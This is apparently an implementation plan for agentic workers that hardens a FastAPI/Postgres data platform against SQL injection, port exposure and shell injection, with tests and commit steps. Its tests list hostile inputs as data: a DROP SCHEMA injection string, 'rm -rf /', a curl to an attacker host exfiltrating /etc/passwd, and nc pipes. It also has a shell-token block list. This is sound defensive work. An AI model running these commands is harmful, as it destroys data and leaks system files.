# Security Critical Pack (B1 - B5) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Eliminate critical SQL injection vulnerabilities in Postgres catalog and ingestion status, close network exposure with 127.0.0.1 host binding, block shell injection / RCE in DAG notify_command, and secure source deletion in frontend with 423 active-run lock protection.

**Architecture:**
- **Backend**: `catalog.py` uses parameterized `sql.Literal` and strict function whitelist for column defaults. `ingestion_status.py` uses `sql.Identifier` for all table queries. `validator.py` validates `dest_table`/`table` against `NAME_RE` and strictly blocks shell injection in `notify_command`.
- **Infrastructure**: `docker-compose.yml` binds exposed ports to `127.0.0.1` by default.
- **Frontend**: `dlt/page.tsx` and `dlt/[source]/page.tsx` respect 423 locks during deletion with a two-step Force Delete dialog.

**Tech Stack:** FastAPI / Python 3.12, PostgreSQL 18, Next.js 16 / React 19, Docker Compose, Playwright CDP.

## Global Constraints
- Trả lời bằng **tiếng Việt**. Tên hàm/model/table giữ tiếng Anh (`snake_case` / `camelCase`).
- Commit local sau mỗi task hoàn thành, **KHÔNG push**.
- Bắt buộc kiểm thử Web UI & chụp ảnh trực quan (Playwright E2E screenshots) sau khi hoàn tất thay đổi frontend.

---

### Task 1: B1 - Parameterize & Whitelist Safe DEFAULT Expressions in `catalog.py`

**Files:**
- Modify: `backend/platform/app/catalog.py`
- Test: `backend/platform/tests/test_catalog.py`

**Interfaces:**
- Consumes: `default: Any`
- Produces: `_format_safe_default(default: Any) -> sql.Composable`

- [ ] **Step 1: Write failing tests for SQL injection in DEFAULT expression in `test_catalog.py`**
```python
def test_add_column_sql_injection_rejected():
    with pytest.raises(ValueError, match="không hợp lệ hoặc không an toàn"):
        add_column("raw", "orders", {
            "name": "hacked_col",
            "data_type": "text",
            "default": "0; DROP SCHEMA mart CASCADE; --"
        })

def test_add_column_safe_defaults():
    # Test valid literal and function defaults
    res_int = _format_safe_default(10)
    assert res_int is not None
    res_str = _format_safe_default("active")
    assert res_str is not None
    res_fn = _format_safe_default("now()")
    assert res_fn is not None
```

- [ ] **Step 2: Run pytest to verify test fails**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_catalog.py::test_add_column_sql_injection_rejected -v`
Expected: FAIL

- [ ] **Step 3: Implement `_format_safe_default` and update `add_column` / `alter_column`**
```python
SAFE_DEFAULT_FUNCTIONS = {
    "now()", "current_timestamp", "current_date", "current_time",
    "gen_random_uuid()", "uuid_generate_v4()", "null", "true", "false"
}

def _format_safe_default(default: Any) -> sql.Composable:
    if default is None:
        return sql.SQL("NULL")
    if isinstance(default, bool):
        return sql.SQL("TRUE" if default else "FALSE")
    if isinstance(default, (int, float)):
        return sql.Literal(default)
    
    val_str = str(default).strip()
    if val_str.lower() in SAFE_DEFAULT_FUNCTIONS:
        return sql.SQL(val_str.upper())
    
    # Check if numeric string
    try:
        if "." in val_str:
            return sql.Literal(float(val_str))
        return sql.Literal(int(val_str))
    except ValueError:
        pass
    
    # Quoted string or raw literal string
    if val_str.startswith("'") and val_str.endswith("'") and len(val_str) >= 2:
        inner = val_str[1:-1]
        if ";" in inner or "--" in inner or "/*" in inner:
            raise ValueError(f"Giá trị default '{val_str}' không hợp lệ hoặc không an toàn.")
        return sql.Literal(inner)
    
    # Simple alphanumeric string value
    if re.match(r"^[a-zA-Z0-9_\-.]+$", val_str):
        return sql.Literal(val_str)

    raise ValueError(f"Giá trị default '{val_str}' không hợp lệ hoặc không an toàn.")
```

- [ ] **Step 4: Run pytest to verify all catalog tests pass**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_catalog.py -v`
Expected: PASS

- [ ] **Step 5: Commit Task 1**
```bash
git add backend/platform/app/catalog.py backend/platform/tests/test_catalog.py
git commit -m "security(catalog): parameterize and whitelist default expressions against SQL injection"
```

---

### Task 2: B2 - Host Binding & Default API Token Setup

**Files:**
- Modify: `docker-compose.yml`
- Modify: `.env.example`

**Interfaces:**
- Consumes: Environment variable `HOST_BIND`
- Produces: Default `127.0.0.1` binding on all published container ports.

- [ ] **Step 1: Update `docker-compose.yml` port mappings to default to `127.0.0.1`**
- Set `${HOST_BIND:-127.0.0.1}:${PLATFORM_API_PORT:-8010}:8000`
- Set `${HOST_BIND:-127.0.0.1}:${PLATFORM_WEB_PORT:-3010}:3000`
- Set `${HOST_BIND:-127.0.0.1}:${AIRFLOW_PORT:-8080}:8080`
- Set `${HOST_BIND:-127.0.0.1}:${AIRFLOW_API_PORT:-8000}:8000`

- [ ] **Step 2: Update `.env.example` with `HOST_BIND=127.0.0.1` and `PLATFORM_API_TOKEN`**

- [ ] **Step 3: Validate docker compose configuration**
Run: `docker compose config | grep -E "8010|3010|8080"`
Expected: Displays `127.0.0.1` as host IP.

- [ ] **Step 4: Commit Task 2**
```bash
git add docker-compose.yml .env.example
git commit -m "security(infra): bind exposed container ports to 127.0.0.1 by default"
```

---

### Task 3: B3 - Fix 2nd-Order SQL Injection in `ingestion_status.py` & Enforce `NAME_RE` in `validator.py`

**Files:**
- Modify: `backend/platform/app/ingestion_status.py`
- Modify: `backend/platform/app/bundle/validator.py`
- Test: `backend/platform/tests/test_validator_warnings.py`

**Interfaces:**
- Consumes: `dlt_source` spec (`dest_table`, `table`)
- Produces: Strict identifier validation and safe SQL formatting.

- [ ] **Step 1: Write test for invalid `dest_table` and `table` in `test_validator_warnings.py`**
```python
def test_validator_rejects_unsafe_dest_table_and_table():
    ws = WorkspaceDoc(
        system=SystemDoc(kind="system", version=1, metadata=ResourceMetadata(name="ws"), spec={}),
        resources=[
            ResourceDoc(
                kind="dlt_source",
                version=1,
                path="sources/bad.yaml",
                metadata=ResourceMetadata(name="bad_source"),
                spec={"source_type": "postgres", "connection": "pg_raw", "table": "orders; DROP TABLE", "dest_table": "bad\"--"}
            )
        ]
    )
    errors = validate_workspace(ws, {"pg_raw"})
    assert any("dest_table" in e for e in errors)
    assert any("table" in e for e in errors)
```

- [ ] **Step 2: Run test to verify it fails**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_validator_warnings.py::test_validator_rejects_unsafe_dest_table_and_table -v`
Expected: FAIL

- [ ] **Step 3: Update `validator.py` and `ingestion_status.py`**
- In `validator.py`: enforce `NAME_RE` on `spec.get("dest_table")` and `spec.get("table")`.
- In `ingestion_status.py`: format queries using `sql.SQL("SELECT count(*) AS cnt FROM raw.{}").format(sql.Identifier(dest_table))`.

- [ ] **Step 4: Run pytest to verify all validator tests pass**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_validator_warnings.py -v`
Expected: PASS

- [ ] **Step 5: Commit Task 3**
```bash
git add backend/platform/app/ingestion_status.py backend/platform/app/bundle/validator.py backend/platform/tests/test_validator_warnings.py
git commit -m "security(validator): enforce NAME_RE on table and dest_table and sanitize SQL queries"
```

---

### Task 4: B4 - Prevent Shell Injection / RCE in DAG `notify_command`

**Files:**
- Modify: `backend/platform/app/bundle/validator.py`
- Test: `backend/platform/tests/test_validator_warnings.py`

**Interfaces:**
- Consumes: `spec.notify_command`
- Produces: Strict block on subshells, command chaining, and dangerous shell tokens.

- [ ] **Step 1: Write test for dangerous `notify_command` in `test_validator_warnings.py`**
```python
def test_validator_rejects_dangerous_notify_command():
    for dangerous in [
        "echo 'done'; rm -rf /",
        "curl http://attacker.com/$(cat /etc/passwd)",
        "echo 'ok' | nc 10.0.0.1 8080",
        "echo `whoami`",
        "python -c 'import os; os.system(\"id\")'",
    ]:
        ws = WorkspaceDoc(
            system=SystemDoc(kind="system", version=1, metadata=ResourceMetadata(name="ws"), spec={}),
            resources=[
                ResourceDoc(
                    kind="dag",
                    version=1,
                    path="dags/test.yaml",
                    metadata=ResourceMetadata(name="test_dag"),
                    spec={"dag_id": "test_dag", "schedule": "@daily", "dlt_sources": [], "notify_command": dangerous}
                )
            ]
        )
        errors = validate_workspace(ws)
        assert any("notify_command" in e for e in errors), f"Should have rejected: {dangerous}"
```

- [ ] **Step 2: Run test to verify it fails**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_validator_warnings.py::test_validator_rejects_dangerous_notify_command -v`
Expected: FAIL

- [ ] **Step 3: Implement `notify_command` validation in `validator.py`**
- Check string length $\le 500$.
- Block tokens: `["`", "$(", ";", "|", "&&", "||", ">", "<", "\n", "\r", "rm ", "sudo", "eval", "python", "bash", "sh ", "mkfifo", "nc "]`.
- Require regex `^[a-zA-Z0-9_\-./:\s'\"=,?&%]+$`.

- [ ] **Step 4: Run pytest to verify**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests/test_validator_warnings.py -v`
Expected: PASS

- [ ] **Step 5: Commit Task 4**
```bash
git add backend/platform/app/bundle/validator.py backend/platform/tests/test_validator_warnings.py
git commit -m "security(validator): block shell injection and RCE tokens in notify_command"
```

---

### Task 5: B5 - Safe Source Deletion & 423 Lock Handling in `/dlt` and `/dlt/[source]`

**Files:**
- Modify: `frontend/src/app/dlt/page.tsx`
- Modify: `frontend/src/app/dlt/[source]/page.tsx`

**Interfaces:**
- Consumes: `apiDeleteSourcePlan`, `apiApply(plan_id, false)`
- Produces: Safe two-stage deletion honoring 423 locks.

- [ ] **Step 1: Update delete flow in `frontend/src/app/dlt/page.tsx`**
- Change `apiApply(planRes.plan_id, true)` to `apiApply(planRes.plan_id, false)`.
- Add `deleteForceConfirm` state handling `ApiError.status === 423` to prompt Force Delete dialog.

- [ ] **Step 2: Update delete flow in `frontend/src/app/dlt/[source]/page.tsx`**
- Change `apiApply(planToDelete.plan_id, true)` to `apiApply(planToDelete.plan_id, false)`.
- Catch `ApiError.status === 423` and prompt Force Delete.
- Add `expectedInput={sourceName}` to `ConfirmDangerDialog`.

- [ ] **Step 3: Run frontend typecheck & build**
Run: `npm --prefix frontend run build`
Expected: Compiled successfully with 0 errors.

- [ ] **Step 4: Commit Task 5**
```bash
git add frontend/src/app/dlt/page.tsx frontend/src/app/dlt/[source]/page.tsx
git commit -m "fix(dlt): honor 423 active run locks during source deletion and require expectedInput"
```

---

### Task 6: Verification & Visual Evidence

**Files:**
- Modify/Create: `walkthrough.md`

- [ ] **Step 1: Run full backend test suite**
Run: `PYTHONPATH=backend/platform backend/platform/.venv/bin/pytest backend/platform/tests`
Expected: 253+ passed, 0 failed.

- [ ] **Step 2: Run frontend production build**
Run: `npm --prefix frontend run build`
Expected: 0 errors.

- [ ] **Step 3: Rebuild docker containers**
Run: `docker compose up -d --build platform-api platform-web`

- [ ] **Step 4: Update `walkthrough.md` with verification results**
- Record all security fixes and test outcomes.
